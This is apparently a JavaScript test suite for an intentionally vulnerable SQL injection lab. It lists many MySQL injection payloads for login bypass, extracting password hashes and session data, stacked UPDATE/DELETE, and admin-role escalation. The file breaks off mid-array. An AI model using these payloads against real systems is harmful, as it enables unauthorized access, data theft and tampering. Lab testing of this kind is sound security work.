const BASE = '/vulnerable/sqli';
const mk = (o) => ({
  expectedResult: 'HTTP 200/500 with SQL execution evidence; vulnerability behavior observed',
  severity: 'High',
  impact: 'SQL injection may expose, modify, or damage data',
  ...o,
});

const cases = [];
let n = 1;
const id = () => `SL-${String(n++).padStart(3,'0')}`;

function addCategory(cat, endpoint, tests) {
  for (const t of tests) cases.push(mk({ id: id(), category: cat, endpoint, ...t }));
}

addCategory('Authentication Bypass', `${BASE}/auth-bypass`, [
  { description:'Valid login baseline', method:'POST', location:'body/json', parameter:'email,password', payload:{email:'admin@shopease.com',password:'admin123'}, expectedResult:'Authenticated or valid credential check response', severity:'Info', impact:'Baseline' },
  { description:'Classic OR bypass in email', method:'POST', location:'body/json', parameter:'email', payload:{email:"' OR '1'='1' -- ",password:'x'}, expectedResult:'Authentication bypass / rows returned' },
  { description:'Comment-based bypass', method:'POST', location:'body/json', parameter:'email', payload:{email:"admin@shopease.com'-- ",password:'x'}, expectedResult:'Authentication bypass' },
  { description:'UNION auth bypass', method:'POST', location:'body/json', parameter:'email', payload:{email:"' UNION SELECT 1,'lab@lab.test','$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.','admin','Lab'-- ",password:'x'}, expectedResult:'Token/user returned' },
  { description:'GET parameter bypass', method:'GET', location:'query', parameter:'email', payload:{email:"' OR 1=1-- ",password:'x'}, expectedResult:'Bypass via query' },
  { description:'Numeric tautology variant', method:'POST', location:'body/json', parameter:'email', payload:{email:"admin' OR 1=1#",password:'x'}, expectedResult:'Bypass attempt executed' },
  { description:'Double-quote variant', method:'POST', location:'body/json', parameter:'email', payload:{email:'" OR "1"="1" -- ',password:'x'}, expectedResult:'Query executed with payload' },
  { description:'OR with parentheses', method:'POST', location:'body/json', parameter:'email', payload:{email:"') OR ('1'='1'-- ",password:'x'}, expectedResult:'Bypass attempt executed' },
]);

addCategory('Error-Based', `${BASE}/error-based`, [
  { description:'Normal search', method:'GET', location:'query', parameter:'q', payload:{q:'watch'}, expectedResult:'200 rows', severity:'Info', impact:'Baseline' },
  { description:'Single quote error', method:'GET', location:'query', parameter:'q', payload:{q:"'"}, expectedResult:'500 dbError' },
  { description:'EXTRACTVALUE error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND EXTRACTVALUE(1,CONCAT(0x7e,DATABASE()))-- "}, expectedResult:'DB error leaks data' },
  { description:'UPDATEXML error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND UPDATEXML(1,CONCAT(0x7e,USER()),1)-- "}, expectedResult:'DB error leaks data' },
  { description:'FLOOR/COUNT error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(DATABASE(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- "}, expectedResult:'Duplicate entry/error' },
  { description:'Syntax break via POST', method:'POST', location:'body/json', parameter:'q', payload:{q:"test'\""}, expectedResult:'Error or executed query' },
  { description:'Subquery type error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND (SELECT * FROM (SELECT DATABASE())a)-- "}, expectedResult:'DB error' },
  { description:'GTID_SUBSET error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND GTID_SUBSET(CONCAT(0x7e,DATABASE()),1)-- "}, expectedResult:'DB error' },
]);

addCategory('UNION-Based', `${BASE}/union-based`, [
  { description:'Normal query', method:'GET', location:'query', parameter:'q', payload:{q:'shoe'}, expectedResult:'200 rows', severity:'Info', impact:'Baseline' },
  { description:'UNION column count 12', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- "}, expectedResult:'UNION rows returned' },
  { description:'UNION extract DATABASE()', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,DATABASE(),3,4,5,6,7,8,9,10,11,12-- "}, expectedResult:'Database name in response' },
  { description:'UNION extract USER()', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,USER(),3,4,5,6,7,8,9,10,11,12-- "}, expectedResult:'DB user in response' },
  { description:'UNION extract tables', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,table_name,3,4,5,6,7,8,9,10,11,12 FROM information_schema.tables WHERE table_schema=DATABASE()-- "}, expectedResult:'Table names returned' },
  { description:'UNION NULL probe', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}, expectedResult:'Executed UNION' },
  { description:'UNION via POST', method:'POST', location:'body/json', parameter:'q', payload:{q:"x%' UNION SELECT 1,@@version,3,4,5,6,7,8,9,10,11,12-- "}, expectedResult:'Version in response' },
  { description:'UNION extract passwords hash', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,email,password_hash,4,5,6,7,8,9,10,11,12 FROM users-- "}, expectedResult:'User data returned' },
]);

addCategory('Boolean-Based Blind', `${BASE}/boolean-blind`, [
  { description:'Baseline true query', method:'GET', location:'query', parameter:'q', payload:{q:'a'}, expectedResult:'Rows returned', severity:'Info', impact:'Baseline' },
  { description:'Boolean true condition', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND 1=1-- "}, expectedResult:'TRUE signal/count>0 possible' },
  { description:'Boolean false condition', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND 1=2-- "}, expectedResult:'FALSE signal/count 0' },
  { description:'Substring true', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND SUBSTRING(DATABASE(),1,1)='s'-- "}, expectedResult:'Boolean inference' },
  { description:'Substring false', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND SUBSTRING(DATABASE(),1,1)='z'-- "}, expectedResult:'Boolean inference' },
  { description:'OR boolean', method:'GET', location:'query', parameter:'q', payload:{q:"zzz%' OR 1=1-- "}, expectedResult:'Many rows returned' },
  { description:'POST boolean true', method:'POST', location:'body/json', parameter:'q', payload:{q:"a%' AND '1'='1'-- "}, expectedResult:'TRUE signal' },
  { description:'POST boolean false', method:'POST', location:'body/json', parameter:'q', payload:{q:"a%' AND '1'='2'-- "}, expectedResult:'FALSE signal' },
]);

addCategory('Time-Based Blind', `${BASE}/time-blind`, [
  { description:'Baseline no delay', method:'GET', location:'query', parameter:'q', payload:{q:'a'}, expectedResult:'Fast response', severity:'Info', impact:'Baseline' },
  { description:'SLEEP(2)', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND SLEEP(2)-- "}, expectedResult:'~2s delay' },
  { description:'IF true sleep', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND IF(1=1,SLEEP(2),0)-- "}, expectedResult:'Delay' },
  { description:'IF false no sleep', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND IF(1=2,SLEEP(2),0)-- "}, expectedResult:'No delay' },
  { description:'BENCHMARK alternative', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND BENCHMARK(5000000,SHA1(1))-- "}, expectedResult:'Delay possible' },
  { description:'POST sleep', method:'POST', location:'body/json', parameter:'q', payload:{q:"a%' AND SLEEP(2)-- "}, expectedResult:'Delay' },
  { description:'Conditional substring sleep', method:'GET', location:'query', parameter:'q', payload:{q:"a%' AND IF(SUBSTRING(DATABASE(),1,1)='s',SLEEP(2),0)-- "}, expectedResult:'Conditional delay' },
  { description:'Heavy query delay', method:'GET', location:'query', parameter:'q', payload:{q:"a%' OR SLEEP(2)-- "}, expectedResult:'Delay' },
]);

addCategory('Stacked Queries', `${BASE}/stacked-queries`, [
  { description:'Baseline id', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'Product returned', severity:'Info', impact:'Baseline' },
  { description:'Stacked SELECT', method:'GET', location:'query', parameter:'id', payload:{id:"1; SELECT 1"}, expectedResult:'Query executed; stacked behavior depends on driver' },
  { description:'Stacked DO SLEEP', method:'GET', location:'query', parameter:'id', payload:{id:"1; DO SLEEP(2)"}, expectedResult:'Delay/stacked execution' },
  { description:'Stacked INSERT audit', method:'POST', location:'body/json', parameter:'id', payload:{id:"1; INSERT INTO audit_logs(action,entity_type,entity_id,new_values,ip_address) VALUES('STACKED','lab',1,'{}','127.0.0.1')"}, expectedResult:'Stacked write attempt', verifyDb: async (db)=>({audit_rows:(await db.rawQuery("SELECT COUNT(*) c FROM audit_logs WHERE action='STACKED'"))[0].c}) },
  { description:'Stacked UPDATE via POST', method:'POST', location:'body/json', parameter:'id', payload:{id:"1; UPDATE users SET phone='999' WHERE id=1"}, expectedResult:'Potential stacked update' },
  { description:'Stacked comment termination', method:'GET', location:'query', parameter:'id', payload:{id:"1; SELECT DATABASE()-- "}, expectedResult:'Executed' },
  { description:'Multiple statements', method:'GET', location:'query', parameter:'id', payload:{id:"1; SELECT USER(); SELECT DATABASE()"}, expectedResult:'Executed' },
  { description:'Stacked DELETE attempt on disposable', method:'POST', location:'body/json', parameter:'id', payload:{id:"1; DELETE FROM cart_items WHERE id=-1"}, expectedResult:'Executed safely' },
]);

addCategory('Second-Order', `${BASE}/second-order`, [
  { description:'Store normal note', method:'POST', location:'body/json', parameter:'username,note', payload:{username:'so_user1',note:'Alice'}, expectedResult:'Stored', severity:'Info', impact:'Baseline' },
  { description:'Trigger normal', method:'GET', location:'query', parameter:'username', payload:{username:'so_user1'}, expectedResult:'Trigger executes' },
  { description:'Store payload', method:'POST', location:'body/json', parameter:'username,note', payload:{username:'so_user2',note:"' OR '1'='1"}, expectedResult:'Payload stored' },
  { description:'Trigger payload', method:'GET', location:'query', parameter:'username', payload:{username:'so_user2'}, expectedResult:'Injected trigger returns rows' },
  { description:'Store UNION payload', method:'POST', location:'body/json', parameter:'username,note', payload:{username:'so_user3',note:"' UNION SELECT 1,email,role FROM users-- "}, expectedResult:'Stored' },
  { description:'Trigger UNION payload', method:'GET', location:'query', parameter:'username', payload:{username:'so_user3'}, expectedResult:'UNION effect in trigger' },
  { description:'Store comment payload', method:'POST', location:'body/json', parameter:'username,note', payload:{username:'so_user4',note:"admin'-- "}, expectedResult:'Stored' },
  { description:'Trigger comment payload', method:'GET', location:'query', parameter:'username', payload:{username:'so_user4'}, expectedResult:'Trigger executed' },
]);

addCategory('Numeric-Based', `${BASE}/numeric-based`, [
  { description:'Baseline numeric id', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'Product 1', severity:'Info', impact:'Baseline' },
  { description:'Numeric OR', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Many rows' },
  { description:'Numeric comment', method:'GET', location:'query', parameter:'id', payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'Numeric UNION', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,2,3,4'}, expectedResult:'UNION row' },
  { description:'Path numeric', method:'GET', location:'path', parameter:'id', payload:{id:'1 OR 1=1'}, endpoint:`${BASE}/numeric-based/1%20OR%201=1`, rawPath:true, expectedResult:'Executed' },
  { description:'POST numeric', method:'POST', location:'body/json', parameter:'id', payload:{id:'2 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Arithmetic injection', method:'GET', location:'query', parameter:'id', payload:{id:'1+1-1'}, expectedResult:'Executed' },
  { description:'Boolean numeric', method:'GET', location:'query', parameter:'id', payload:{id:'1 AND 1=2'}, expectedResult:'No rows or different result' },
]);

addCategory('String-Based', `${BASE}/string-based`, [
  { description:'Baseline brand', method:'GET', location:'query', parameter:'brand', payload:{brand:'Acme'}, expectedResult:'Rows or empty', severity:'Info', impact:'Baseline' },
  { description:'String tautology', method:'GET', location:'query', parameter:'brand', payload:{brand:"' OR '1'='1"}, expectedResult:'Many rows' },
  { description:'String comment', method:'GET', location:'query', parameter:'brand', payload:{brand:"Acme'-- "}, expectedResult:'Executed' },
  { description:'UNION string', method:'GET', location:'query', parameter:'brand', payload:{brand:"' UNION SELECT 1,email,role,4 FROM users-- "}, expectedResult:'User data' },
  { description:'POST string', method:'POST', location:'body/json', parameter:'brand', payload:{brand:"' OR 1=1-- "}, expectedResult:'Rows returned' },
  { description:'Empty string breakout', method:'GET', location:'query', parameter:'brand', payload:{brand:"' OR ''='"}, expectedResult:'Executed' },
  { description:'Case variation', method:'GET', location:'query', parameter:'brand', payload:{brand:"' oR '1'='1"}, expectedResult:'Executed' },
  { description:'Quote stacking', method:'GET', location:'query', parameter:'brand', payload:{brand:"Acme'' OR '1'='1"}, expectedResult:'Executed' },
]);

addCategory('ORDER BY', `${BASE}/order-by`, [
  { description:'Baseline sort id', method:'GET', location:'query', parameter:'sort', payload:{sort:'id'}, expectedResult:'Sorted rows', severity:'Info', impact:'Baseline' },
  { description:'Sort by price desc', method:'GET', location:'query', parameter:'sort', payload:{sort:'price DESC'}, expectedResult:'Sorted' },
  { description:'ORDER BY injection number', method:'GET', location:'query', parameter:'sort', payload:{sort:'1'}, expectedResult:'Executed' },
  { description:'ORDER BY subquery', method:'GET', location:'query', parameter:'sort', payload:{sort:'(SELECT 1)'}, expectedResult:'Executed' },
  { description:'ORDER BY boolean', method:'GET', location:'query', parameter:'sort', payload:{sort:'(CASE WHEN 1=1 THEN id ELSE price END)'}, expectedResult:'Executed' },
  { description:'ORDER BY via POST', method:'POST', location:'body/json', parameter:'sort', payload:{sort:'name DESC'}, expectedResult:'Executed' },
  { description:'ORDER BY error', method:'GET', location:'query', parameter:'sort', payload:{sort:'nonexistent_col'}, expectedResult:'500 dbError' },
  { description:'ORDER BY IF', method:'GET', location:'query', parameter:'sort', payload:{sort:'IF(1=1,id,price)'}, expectedResult:'Executed' },
]);

addCategory('GROUP BY', `${BASE}/group-by`, [
  { description:'Baseline group category_id', method:'GET', location:'query', parameter:'field', payload:{field:'category_id'}, expectedResult:'Grouped rows', severity:'Info', impact:'Baseline' },
  { description:'Group by brand', method:'GET', location:'query', parameter:'field', payload:{field:'brand'}, expectedResult:'Grouped' },
  { description:'GROUP BY injection expression', method:'GET', location:'query', parameter:'field', payload:{field:'category_id,brand'}, expectedResult:'Executed' },
  { description:'GROUP BY with rollup', method:'GET', location:'query', parameter:'field', payload:{field:'category_id WITH ROLLUP'}, expectedResult:'Executed' },
  { description:'GROUP BY number', method:'GET', location:'query', parameter:'field', payload:{field:'1'}, expectedResult:'Executed' },
  { description:'POST group by', method:'POST', location:'body/json', parameter:'field', payload:{field:'category_id'}, expectedResult:'Executed' },
  { description:'GROUP BY subquery', method:'GET', location:'query', parameter:'field', payload:{field:'(SELECT category_id)'}, expectedResult:'Executed or error' },
  { description:'GROUP BY invalid', method:'GET', location:'query', parameter:'field', payload:{field:'nope'}, expectedResult:'500 dbError' },
]);

addCategory('LIKE-Based', `${BASE}/like-based`, [
  { description:'Baseline name', method:'GET', location:'query', parameter:'name', payload:{name:'a'}, expectedResult:'Rows', severity:'Info', impact:'Baseline' },
  { description:'LIKE wildcard abuse', method:'GET', location:'query', parameter:'name', payload:{name:"%' OR 1=1-- "}, expectedResult:'All rows' },
  { description:'LIKE tautology', method:'GET', location:'query', parameter:'name', payload:{name:"' OR '1'='1"}, expectedResult:'Rows returned' },
  { description:'LIKE UNION', method:'GET', location:'query', parameter:'name', payload:{name:"x%' UNION SELECT 1,email,3 FROM users-- "}, expectedResult:'User data' },
  { description:'POST LIKE', method:'POST', location:'body/json', parameter:'name', payload:{name:"' OR 1=1-- "}, expectedResult:'Rows returned' },
  { description:'LIKE underscore wildcard', method:'GET', location:'query', parameter:'name', payload:{name:'_'}, expectedResult:'Executed' },
  { description:'LIKE with comment', method:'GET', location:'query', parameter:'name', payload:{name:"a%'-- "}, expectedResult:'Executed' },
  { description:'LIKE empty', method:'GET', location:'query', parameter:'name', payload:{name:""}, expectedResult:'Executed' },
]);

addCategory('Search-Based', `${BASE}/search-based`, [
  { description:'Normal search', method:'GET', location:'query', parameter:'q', payload:{q:'laptop'}, expectedResult:'Rows', severity:'Info', impact:'Baseline' },
  { description:'Search tautology', method:'GET', location:'query', parameter:'q', payload:{q:"' OR 1=1-- "}, expectedResult:'All rows' },
  { description:'Search UNION', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,email,role,4 FROM users-- "}, expectedResult:'User data' },
  { description:'Search error', method:'GET', location:'query', parameter:'q', payload:{q:"'"}, expectedResult:'500 error' },
  { description:'POST search', method:'POST', location:'body/json', parameter:'q', payload:{q:"' OR 'a'='a"}, expectedResult:'Rows returned' },
  { description:'Boolean search', method:'GET', location:'query', parameter:'q', payload:{q:"x%' AND 1=2-- "}, expectedResult:'Empty or different' },
  { description:'Search with comment', method:'GET', location:'query', parameter:'q', payload:{q:"test%'-- "}, expectedResult:'Executed' },
  { description:'Search subquery', method:'GET', location:'query', parameter:'q', payload:{q:"x%' AND (SELECT 1)=1-- "}, expectedResult:'Executed' },
]);

addCategory('INSERT-Based', `${BASE}/insert-based`, [
  { description:'Normal insert', method:'POST', location:'body/json', parameter:'email', payload:{email:`normal_${Date.now()}@lab.test`,first_name:'N',last_name:'U'}, expectedResult:'Insert success', severity:'Info', impact:'Baseline' },
  { description:'Insert quote break', method:'POST', location:'body/json', parameter:'email', payload:{email:`bad_${Date.now()}'@lab.test`,first_name:'A',last_name:'B'}, expectedResult:'Error or altered behavior' },
  { description:'Insert admin role injection', method:'POST', location:'body/json', parameter:'email', payload:{email:`inj_${Date.now()}@lab.test','x','Injected','Admin','admin',1,1)-- `,first_name:'A',last_name:'B'}, expectedResult:'Injected row', verifyDb: async (db)=>({admin_rows:(await db.rawQuery("SELECT COUNT(*) c FROM users WHERE role='admin' AND email LIKE 'inj_%'"))[0].c}) },
  { description:'Insert via PUT', method:'PUT', location:'body/json', parameter:'email', payload:{email:`put_${Date.now()}@lab.test`,first_name:'P',last_name:'U'}, expectedResult:'Insert executed' },
  { description:'Insert with comment', method:'POST', location:'body/json', parameter:'email', payload:{email:`cmt_${Date.now()}@lab.test'-- `,first_name:'A',last_name:'B'}, expectedResult:'Error or executed' },
  { description:'Insert with stacked attempt', method:'POST', location:'body/json', parameter:'email', payload:{email:`stk_${Date.now()}@lab.test'); INSERT INTO audit_logs(action,entity_type,entity_id,new_values,ip_address) VALUES('INS_STACK','lab',1,'{}','127.0.0.1')-- `,first_name:'A',last_name:'B'}, expectedResult:'Executed' },
  { description:'Insert function injection', method:'POST', location:'body/json', parameter:'first_name', payload:{email:`fn_${Date.now()}@lab.test`,first_name:"',(SELECT DATABASE()),'x','customer',1,0)-- ",last_name:'B'}, expectedResult:'Executed' },
  { description:'Insert duplicate/error behavior', method:'POST', location:'body/json', parameter:'email', payload:{email:'admin@shopease.com',first_name:'A',last_name:'B'}, expectedResult:'DB error duplicate' },
]);

addCategory('UPDATE-Based', `${BASE}/update-based`, [
  { description:'Normal update', method:'PUT', location:'body/json', parameter:'id,phone', payload:{id:1,phone:'5550001'}, expectedResult:'affectedRows>=1', severity:'Info', impact:'Baseline' },
  { description:'Update injection in phone', method:'PUT', location:'body/json', parameter:'phone', payload:{id:2,phone:"x', role='admin' WHERE id=2-- "}, expectedResult:'Role/state changed', verifyDb: async (db)=>({user2:(await db.rawQuery('SELECT id,role,phone FROM users WHERE id=2'))[0]}) },
  { description:'PATCH update', method:'PATCH', location:'body/json', parameter:'id,phone', payload:{id:3,phone:'5550003'}, expectedResult:'Executed' },
  { description:'Update with boolean', method:'PUT', location:'body/json', parameter:'phone', payload:{id:4,phone:"x' OR '1'='1"}, expectedResult:'Executed' },
  { description:'Update numeric id injection', method:'POST', location:'body/json', parameter:'id', payload:{id:'1 OR 1=1',phone:'999'}, expectedResult:'Mass update effect', verifyDb: async (db)=>({phones999:(await db.rawQuery("SELECT COUNT(*) c FROM users WHERE phone='999'"))[0].c}) },
  { description:'Update with subquery', method:'PUT', location:'body/json', parameter:'phone', payload:{id:5,phone:"(SELECT DATABASE())"}, expectedResult:'Executed' },
  { description:'Update error payload', method:'PUT', location:'body/json', parameter:'phone', payload:{id:1,phone:"'"}, expectedResult:'500 error' },
  { description:'Update reset phone', method:'PUT', location:'body/json', parameter:'id,phone', payload:{id:1,phone:'5550001'}, expectedResult:'Cleanup/update executed', severity:'Info', impact:'Cleanup' },
]);

addCategory('DELETE-Based', `${BASE}/delete-based`, [
  { description:'Create disposable cart item', method:'POST', location:'setup', parameter:'setup', payload:{}, expectedResult:'Disposable row created', severity:'Info', impact:'Setup', setup: async (db)=>{ await db.rawQuery("INSERT INTO cart_items (cart_id,product_id,quantity,price_at_time) SELECT c.id,1,1,10.00 FROM cart c ORDER BY c.id LIMIT 1"); const r=await db.rawQuery('SELECT id FROM cart_items ORDER BY id DESC LIMIT 1'); return {disposable_cart_item_id:r[0].id}; } },
  { description:'Normal delete by id', method:'DELETE', location:'query', parameter:'id', payload:{id:'-1'}, expectedResult:'No rows affected', severity:'Info', impact:'Baseline' },
  { description:'Delete with OR true', method:'POST', location:'body/json', parameter:'id', payload:{id:'-1 OR 1=1'}, expectedResult:'Delete injection executed', verifyDb: async (db)=>({cart_items:(await db.rawQuery('SELECT COUNT(*) c FROM cart_items'))[0].c}) },
  { description:'Delete with comment', method:'DELETE', location:'query', parameter:'id', payload:{id:'-1-- '}, expectedResult:'Executed' },
  { description:'Delete via path', method:'DELETE', location:'path', parameter:'id', endpoint:`${BASE}/delete-based/-1%20OR%201=1`, rawPath:true, payload:{id:'-1 OR 1=1'}, expectedResult:'Executed' },
  { description:'Delete boolean false', method:'POST', location:'body/json', parameter:'id', payload:{id:'-1 AND 1=2'}, expectedResult:'No effect' },
  { description:'Delete subquery', method:'POST', location:'body/json', parameter:'id', payload:{id:'(SELECT -1)'}, expectedResult:'Executed' },
  { description:'Delete invalid syntax', method:'POST', location:'body/json', parameter:'id', payload:{id:"'"}, expectedResult:'500 error' },
]);

addCategory('LIMIT/OFFSET', `${BASE}/limit-offset`, [
  { description:'Baseline limit', method:'GET', location:'query', parameter:'limit,offset', payload:{limit:'5',offset:'0'}, expectedResult:'5 rows', severity:'Info', impact:'Baseline' },
  { description:'Large offset', method:'GET', location:'query', parameter:'limit,offset', payload:{limit:'5',offset:'1000'}, expectedResult:'Executed' },
  { description:'LIMIT injection', method:'GET', location:'query', parameter:'limit', payload:{limit:'1; SELECT 1',offset:'0'}, expectedResult:'Executed/stacked behavior' },
  { description:'OFFSET injection', method:'GET', location:'query', parameter:'offset', payload:{limit:'5',offset:'0 UNION SELECT 1'}, expectedResult:'Error or executed' },
  { description:'POST limit/offset', method:'POST', location:'body/json', parameter:'limit,offset', payload:{limit:'2',offset:'1'}, expectedResult:'Executed' },
  { description:'LIMIT expression', method:'GET', location:'query', parameter:'limit', payload:{limit:'1+1',offset:'0'}, expectedResult:'Executed' },
  { description:'Negative offset error', method:'GET', location:'query', parameter:'offset', payload:{limit:'5',offset:'-1'}, expectedResult:'Error' },
  { description:'LIMIT boolean expression', method:'GET', location:'query', parameter:'limit', payload:{limit:'(SELECT 2)',offset:'0'}, expectedResult:'Executed' },
]);

addCategory('Out-of-Band', `${BASE}/out-of-band`, [
  { description:'Baseline OOB', method:'GET', location:'query', parameter:'id,marker', payload:{id:'1',marker:'oob_base'}, expectedResult:'Callback row created', severity:'Info', impact:'Baseline' },
  { description:'OOB injected id', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1',marker:'oob_inj1'}, expectedResult:'Query executed and callback stored' },
  { description:'OOB POST', method:'POST', location:'body/json', parameter:'id,marker', payload:{id:'2',marker:'oob_post'}, expectedResult:'Callback stored' },
  { description:'OOB with UNION in id', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,email,role FROM users LIMIT 1',marker:'oob_union'}, expectedResult:'Executed/callback' },
  { description:'OOB marker check', method:'GET', location:'query', parameter:'marker', payload:{id:'1',marker:'oob_check'}, expectedResult:'Callback retrievable', verifyDb: async (db)=>({oob_rows:(await db.rawQuery("SELECT COUNT(*) c FROM oob_callbacks WHERE marker='oob_check'"))[0].c}) },
  { description:'OOB error payload', method:'GET', location:'query', parameter:'id', payload:{id:"1'",marker:'oob_err'}, expectedResult:'500 error' },
  { description:'OOB path variant', method:'GET', location:'path', endpoint:`${BASE}/out-of-band/1`, rawPath:true, parameter:'marker', payload:{marker:'oob_path'}, expectedResult:'Executed' },
  { description:'OOB second callback', method:'POST', location:'body/json', parameter:'id,marker', payload:{id:'3',marker:`oob_${Date.now()}`}, expectedResult:'Callback stored' },
]);

addCategory('JSON/API-Based', `${BASE}/json-api`, [
  { description:'Normal JSON filter', method:'POST', location:'body/json', parameter:'filter', payload:{filter:'Acme'}, expectedResult:'Executed', severity:'Info', impact:'Baseline' },
  { description:'JSON tautology', method:'POST', location:'body/json', parameter:'filter', payload:{filter:"' OR '1'='1"}, expectedResult:'Many rows' },
  { description:'JSON UNION', method:'POST', location:'body/json', parameter:'filter', payload:{filter:"' UNION SELECT 1,email,role,4 FROM users-- "}, expectedResult:'User data' },
  { description:'JSON object payload', method:'POST', location:'body/json', parameter:'filter', payload:{filter:{brand:"' OR 1=1-- "}}, expectedResult:'Executed' },
  { description:'PUT JSON', method:'PUT', location:'body/json', parameter:'filter', payload:{filter:"' OR 1=1-- "}, expectedResult:'Executed' },
  { description:'JSON error', method:'POST', location:'body/json', parameter:'filter', payload:{filter:"'"}, expectedResult:'500 error' },
  { description:'JSON comment', method:'POST', location:'body/json', parameter:'filter', payload:{filter:"Acme'-- "}, expectedResult:'Executed' },
  { description:'JSON nested string', method:'POST', location:'body/json', parameter:'filter', payload:{filter:{"$ne":"x' OR '1'='1"}}, expectedResult:'Executed' },
]);

addCategory('Stored Procedure', `${BASE}/stored-procedure`, [
  { description:'Baseline proc call', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'Orders or proc error if not permitted', severity:'Info', impact:'Baseline' },
  { description:'Proc injection tautology', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Executed/injected' },
  { description:'Proc UNION attempt', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,2,3,4,5'}, expectedResult:'Executed/error' },
  { description:'POST proc', method:'POST', location:'body/json', parameter:'id', payload:{id:'1'}, expectedResult:'Executed' },
  { description:'Proc comment', method:'GET', location:'query', parameter:'id', payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'Proc stacked attempt', method:'GET', location:'query', parameter:'id', payload:{id:'1; SELECT 1'}, expectedResult:'Executed/error' },
  { description:'Proc invalid', method:'GET', location:'query', parameter:'id', payload:{id:"'"}, expectedResult:'500 error' },
  { description:'Proc zero', method:'GET', location:'query', parameter:'id', payload:{id:'0'}, expectedResult:'Executed' },
]);

addCategory('Header-Based', `${BASE}/header-based`, [
  { description:'Baseline header', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':'Mozilla'}, expectedResult:'Executed', severity:'Info', impact:'Baseline' },
  { description:'Header tautology', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"' OR '1'='1"}, expectedResult:'Rows returned' },
  { description:'Header UNION', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"' UNION SELECT 1,email,role FROM users-- "}, expectedResult:'User data' },
  { description:'Header comment', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"admin'-- "}, expectedResult:'Executed' },
  { description:'POST with header', method:'POST', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"' OR 1=1-- "}, expectedResult:'Executed' },
  { description:'Header error', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"'"}, expectedResult:'500 error' },
  { description:'Header boolean false', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"' AND '1'='2"}, expectedResult:'Different response' },
  { description:'Header time payload', method:'GET', location:'header', parameter:'x-lab-ua', payload:{'x-lab-ua':"' OR SLEEP(2)-- "}, expectedResult:'Delay' },
]);

addCategory('Cookie-Based', `${BASE}/cookie-based`, [
  { description:'Baseline cookie', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:'abc123'}, expectedResult:'Executed', severity:'Info', impact:'Baseline' },
  { description:'Cookie tautology', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"' OR '1'='1"}, expectedResult:'Rows returned' },
  { description:'Cookie UNION', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"' UNION SELECT 1,user_id,ip_address,last_activity FROM sessions-- "}, expectedResult:'Session data' },
  { description:'Cookie comment', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"abc'-- "}, expectedResult:'Executed' },
  { description:'POST cookie injection', method:'POST', location:'cookie', parameter:'lab_session', payload:{lab_session:"' OR 1=1-- "}, expectedResult:'Executed' },
  { description:'Cookie error', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"'"}, expectedResult:'500 error' },
  { description:'Cookie boolean false', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"' AND 1=2-- "}, expectedResult:'Empty/different' },
  { description:'Cookie encoded quote', method:'GET', location:'cookie', parameter:'lab_session', payload:{lab_session:"%27 OR %271%27=%271"}, expectedResult:'Executed' },
]);

addCategory('HTTP POST Body', `${BASE}/post-body`, [
  { description:'Normal POST', method:'POST', location:'body/form', parameter:'email', payload:{email:'admin@shopease.com'}, expectedResult:'Row returned', severity:'Info', impact:'Baseline' },
  { description:'POST tautology', method:'POST', location:'body/form', parameter:'email', payload:{email:"' OR '1'='1"}, expectedResult:'Rows returned' },
  { description:'POST UNION', method:'POST', location:'body/form', parameter:'email', payload:{email:"' UNION SELECT 1,email,role,first_name FROM users-- "}, expectedResult:'User data' },
  { description:'POST comment', method:'POST', location:'body/form', parameter:'email', payload:{email:"admin@shopease.com'-- "}, expectedResult:'Executed' },
